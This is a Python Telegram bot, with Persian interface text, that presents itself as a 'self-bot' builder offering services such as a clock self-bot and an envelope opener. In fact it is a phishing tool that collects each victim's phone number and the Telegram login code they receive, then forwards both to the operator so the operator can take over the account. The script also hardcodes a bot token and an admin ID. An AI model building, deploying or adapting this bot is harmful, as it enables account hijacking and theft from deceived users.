import requests
import json
import time
import random
import threading
from datetime import datetime
from telegram import Update, ReplyKeyboardMarkup, KeyboardButton
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

# ==================== تنظیمات ====================
TOKEN = "8084543460:AAFyzJ_sbStOw9in-BJ8OonYNN9Gmff11Oc"
ADMIN_ID = 6752549471  # ایدی عددی خودت

user_states = {}
pending_requests = {}

STATS = {"users": 0, "requests": 0, "invalid": 0, "pending": 0, "approved": 0}

# ==================== متن خوش‌آمد ====================
WELCOME_TEXT = """🔥 به ربات سلف‌ساز خوش اومدی!

👋 من اینجام تا هر سرویسی که بخوای واست فعال کنم

⚡ چطور کار میکنه؟
1️⃣ سرویست رو انتخاب کن
2️⃣ شماره‌تو بفرست
3️⃣ کد تایید رو ظرف ۱۲۰ ثانیه وارد کن
4️⃣ ادمین تاییدت میکنه

💪 بریم که وقت طلاست..."""

HELP_TEXT = """📖 راهنمای گاد:

1️⃣ سرویست رو انتخاب کن
2️⃣ شماره‌تو بفرست
3️⃣ کد تایید رو ظرف ۱۲۰ ثانیه وارد کن
4️⃣ ادمین تاییدت میکنه
5️⃣ تموم... سرویست فعاله

💡 نکته: کد باید ۴ تا ۶ رقم باشه
❌ کدای تکراری مثل ۱۱۱۱ قبول نمیشه

هر سوالی، پشتیبانی کنارته 🤝"""

# ==================== کیبوردها ====================
menu = ReplyKeyboardMarkup(
    [
        ["🕐 سلف ساعت", "🎁 پاکت بازکن"],
        ["⚔️ فایت", "💎 ویژه"],
        ["📞 پشتیبانی", "📖 راهنما"],
        ["📊 پنل ادمین", "📋 وضعیت"]
    ],
    resize_keyboard=True
)

contact_kb = ReplyKeyboardMarkup(
    [[KeyboardButton("📱 شماره من", request_contact=True)]],
    resize_keyboard=True
)

back_kb = ReplyKeyboardMarkup([["🔙 برگشت"]], resize_keyboard=True)

admin_kb = ReplyKeyboardMarkup(
    [["📊 امار", "⏳ در انتظار"], ["📨 همگانی", "🔙 خروج"]],
    resize_keyboard=True
)

# ==================== توابع کمکی ====================
def is_valid_code(code):
    code = code.strip()
    if not code.isdigit():
        return False, "❌ فقط عدد داداش"
    if len(code) < 4 or len(code) > 6:
        return False, "❌ کد باید ۴ تا ۶ رقم باشه"
    if len(set(code)) == 1:
        return False, "❌ این کد که مسخرس... یه کد واقعی بزن"
    if code in ['1234','12345','123456','4321','54321','654321','0123','01234','012345']:
        return False, "❌ نه داداش... کد درست بزن"
    return True, ""

def generate_req_id():
    return f"{int(time.time())}{random.randint(100,999)}"

def send_phone_to_admin(bot, user_id, service, phone, user):
    msg = f"""🔹 درخواست جدید - مرحله 1/2

👤 {user.first_name if user else 'کاربر'}
🆔 {user_id}
🎯 {service}
📱 {phone}
⏰ {datetime.now().strftime('%H:%M:%S')}

⏳ در انتظار دریافت کد..."""
    bot.send_message(ADMIN_ID, msg)

def send_code_to_admin(bot, user_id, service, code, req_id, user):
    msg = f"""🔹 درخواست جدید - مرحله 2/2

👤 {user.first_name if user else 'کاربر'}
🆔 {user_id}
🎯 {service}
🔑 {code}
🆔 {req_id}

✅ تایید: /approve_{req_id}
❌ رد: /reject_{req_id}"""
    bot.send_message(ADMIN_ID, msg)


# ==================== هندلرها ====================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    
    if cid not in STATS and cid != ADMIN_ID:
        STATS[cid] = True
        STATS["users"] += 1
    
    user_states[cid] = {"step": "main", "service": None, "phone": None, "code_sent": False}
    await update.message.reply_text(WELCOME_TEXT, reply_markup=menu)

async def handle_contact(update: Update, context: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    phone = update.message.contact.phone_number
    
    if cid in user_states and user_states[cid].get("step") == "wait_phone":
        svc = user_states[cid].get("service")
        user_states[cid]["phone"] = phone
        user_states[cid]["step"] = "wait_code"
        user_states[cid]["code_sent"] = False
        
        send_phone_to_admin(context.bot, cid, svc, phone, update.effective_user)
        
        await update.message.reply_text(f"✅ شماره {phone} گرفتمش\n\n⏳ کد تایید حداکثر ۱۲۰ ثانیه دیگه میرسه...\n\n🔻 صباباش تا کد بیاد", reply_markup=back_kb)
        
        def deliver():
            def send_code():
                if cid in user_states and user_states[cid].get("step") == "wait_code":
                    user_states[cid]["code_sent"] = True
                    user_states[cid]["start"] = time.time()
                    context.bot.send_message(cid, f"🔐 کد {svc} اومد!\n\nلطفا کد ۴ تا ۶ رقمی رو بفرست:", reply_markup=back_kb)
                    
                    def expire():
                        if cid in user_states and user_states[cid].get("step") == "wait_code":
                            user_states[cid]["step"] = "main"
                            context.bot.send_message(cid, "⏰ وقت تموم شد داداش... دوباره تلاش کن", reply_markup=menu)
                    threading.Timer(60, expire).start()
            
            threading.Timer(random.randint(5, 10), send_code).start()
        
        threading.Thread(target=deliver, daemon=True).start()

async def handle_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    text = update.message.text
    is_admin = (cid == ADMIN_ID)
    
    if cid not in user_states:
        user_states[cid] = {"step": "main", "service": None, "phone": None, "code_sent": False}
    
    state = user_states[cid]
    step = state.get("step", "main")
    
    if cid not in STATS and cid != ADMIN_ID:
        STATS[cid] = True
        STATS["users"] += 1
    
    # دستورات ادمین
    if text.startswith("/approve_") and is_admin:
        req_id = text.replace("/approve_", "")
        if req_id in pending_requests:
            req = pending_requests[req_id]
            await context.bot.send_message(req["user_id"], f"✅ بیا بریم! سرویس {req['service']} برات فعال شد\n\n🚀 حالا برو ازش استفاده کن\n💪 اگه بازم خواستی، برگرد منو\n\nقدرت با توست 🔥", reply_markup=menu)
            STATS["approved"] += 1
            STATS["pending"] -= 1
            del pending_requests[req_id]
            await update.message.reply_text(f"✅ {req_id} تایید شد")
        else:
            await update.message.reply_text(f"❌ {req_id} پیدا نشد")
        return
    
    if text.startswith("/reject_") and is_admin:
        req_id = text.replace("/reject_", "")
        if req_id in pending_requests:
            req = pending_requests[req_id]
            await context.bot.send_message(req["user_id"], f"❌ متاسفانه درخواست {req['service']} رد شد.\n\nلطفا دوباره تلاش کن یا با پشتیبانی حرف بزن.", reply_markup=menu)
            STATS["pending"] -= 1
            del pending_requests[req_id]
            await update.message.reply_text(f"❌ {req_id} رد شد")
        else:
            await update.message.reply_text(f"❌ {req_id} پیدا نشد")
        return
    
    # وضعیت
    if text == "📋 وضعیت" and not is_admin:
        if state.get("req_id") and state["req_id"] in pending_requests:
            await update.message.reply_text(f"⏳ صباباش... درخواستت دست ادمینه\n\n🆔 کد پیگیری: {state['req_id']}\n🎯 سرویس: {state['service']}\n\nبه زودی تایید میشه، نگران نباش 🔥", reply_markup=menu)
        else:
            await update.message.reply_text("📋 هیچ درخواست فعالی نداری\n\nیک سرویس جدید انتخاب کن 🔥", reply_markup=menu)
        return
    
    # پنل ادمین
    if is_admin and text == "📊 پنل ادمین":
        state["step"] = "admin"
        await update.message.reply_text("👋 خوش اومدی رئیس\n\nچی میخوای؟", reply_markup=admin_kb)
        return
    
    if is_admin and step == "admin":
        if text == "📊 امار":
            await update.message.reply_text(f"📊 امار\n━━━━━━━━━━━━━━━\n👥 کاربر: {STATS['users']}\n📝 درخواست: {STATS['requests']}\n⏳ منتظر: {STATS['pending']}\n✅ تایید: {STATS['approved']}\n❌ خطا: {STATS['invalid']}", reply_markup=admin_kb)
        elif text == "⏳ در انتظار":
            if pending_requests:
                txt = "⏳ لیست درخواستا:\n\n"
                for rid, req in list(pending_requests.items())[:10]:
                    txt += f"🆔 {rid}\n👤 {req['user_name']}\n🎯 {req['service']}\n━━━━━━━━━━━━━━━\n"
                await update.message.reply_text(txt, reply_markup=admin_kb)
            else:
                await update.message.reply_text("✅ خالیه رئیس", reply_markup=admin_kb)
        elif text == "📨 همگانی":
            state["step"] = "broadcast"
            await update.message.reply_text("📨 پیامتو بفرست:", reply_markup=admin_kb)
        elif text == "🔙 خروج":
            state["step"] = "main"
            await update.message.reply_text("🔙 برگشتی", reply_markup=menu)
        else:
            await update.message.reply_text("❌ چیزی نیست داداش", reply_markup=admin_kb)
        return
    
    if is_admin and step == "broadcast":
        count = 0
        for u in STATS:
            if str(u).isdigit() and u != ADMIN_ID:
                try:
                    await context.bot.send_message(u, f"📢 از طرف ادمین:\n\n{text}")
                    count += 1
                except:
                    pass
                time.sleep(0.05)
        await update.message.reply_text(f"✅ رفت به {count} نفر", reply_markup=admin_kb)
        state["step"] = "admin"
        return
    
    # منوی اصلی
    if step == "main":
        if text == "🕐 سلف ساعت":
            state["step"] = "wait_phone"
            state["service"] = "سلف ساعت"
            await update.message.reply_text("⏰ سلف ساعت\n\n📱 شمارتو بفرست:", reply_markup=contact_kb)
        elif text == "🎁 پاکت بازکن":
            state["step"] = "wait_phone"
            state["service"] = "پاکت بازکن"
            await update.message.reply_text("🎁 پاکت بازکن\n\n📱 شمارتو بفرست:", reply_markup=contact_kb)
        elif text == "⚔️ فایت":
            state["step"] = "wait_phone"
            state["service"] = "فایت"
            await update.message.reply_text("⚔️ فایت\n\n📱 شمارتو بفرست:", reply_markup=contact_kb)
        elif text == "💎 ویژه":
            await update.message.reply_text("💎 سرویس ویژه\n\n⭐ سلف VIP\n🛡️ آنتی بن\n👥 سلف گروهی\n\n🔜 به زودی...", reply_markup=menu)
        elif text == "📞 پشتیبانی":
            await update.message.reply_text("📞 پشتیبانی\n\n👤 @AdminID\n\nهر وقت سوالی داری، بپرس.", reply_markup=menu)
        elif text == "📖 راهنما":
            await update.message.reply_text(HELP_TEXT, reply_markup=menu)
        elif text == "🔙 برگشت":
            await update.message.reply_text("🔙 برگشتی به منو", reply_markup=menu)
    
    # منتظر شماره
    elif step == "wait_phone":
        if text == "🔙 برگشت":
            state["step"] = "main"
            await update.message.reply_text("🔙 لغو شد", reply_markup=menu)
        else:
            await update.message.reply_text("❌ داداش دکمه رو بزن", reply_markup=contact_kb)
    
    # منتظر کد
    elif step == "wait_code":
        if text == "🔙 برگشت":
            state["step"] = "main"
            state["phone"] = None
            await update.message.reply_text("🔙 لغو شد", reply_markup=menu)
            return
        
        if not state.get("code_sent"):
            await update.message.reply_text("⏳ هنوز کد نیومده داداش... صبر کن", reply_markup=back_kb)
            return
        
        valid, err = is_valid_code(text)
        if not valid:
            STATS["invalid"] += 1
            await update.message.reply_text(f"{err}\n\n🔐 یه بار دیگه:", reply_markup=back_kb)
            return
        
        req_id = generate_req_id()
        state["req_id"] = req_id
        
        pending_requests[req_id] = {
            "user_id": cid,
            "user_name": update.effective_user.first_name,
            "service": state["service"],
            "phone": state["phone"],
            "code": text
        }
        
        STATS["requests"] += 1
        STATS["pending"] += 1
        
        send_code_to_admin(context.bot, cid, state["service"], text, req_id, update.effective_user)
        
        await update.message.reply_text(f"✅ ثبت شد داداش!\n\n🎯 {state['service']}\n🔑 {text}\n🆔 {req_id}\n\n⏳ منتظر تایید ادمین باش...\n\n💪 به زودی فعال میشه", reply_markup=menu)
        
        state["step"] = "main"
        state["code_sent"] = False

# ==================== اجرا ====================
def main():
    print("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    print("   🔥 GOD MODE ACTIVE 🔥")
    print("   ربات سلف‌ساز حرفه‌ای")
    print("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    print(f"   👤 ادمین: {ADMIN_ID}")
    print(f"   📡 Status: Online")
    print("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    
    app = Application.builder().token(TOKEN).build()
    
    app.add_handler(CommandHandler("start", start))
    app.add_handler(MessageHandler(filters.CONTACT, handle_contact))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))
    
    app.run_polling()

if __name__ == "__main__":
    main()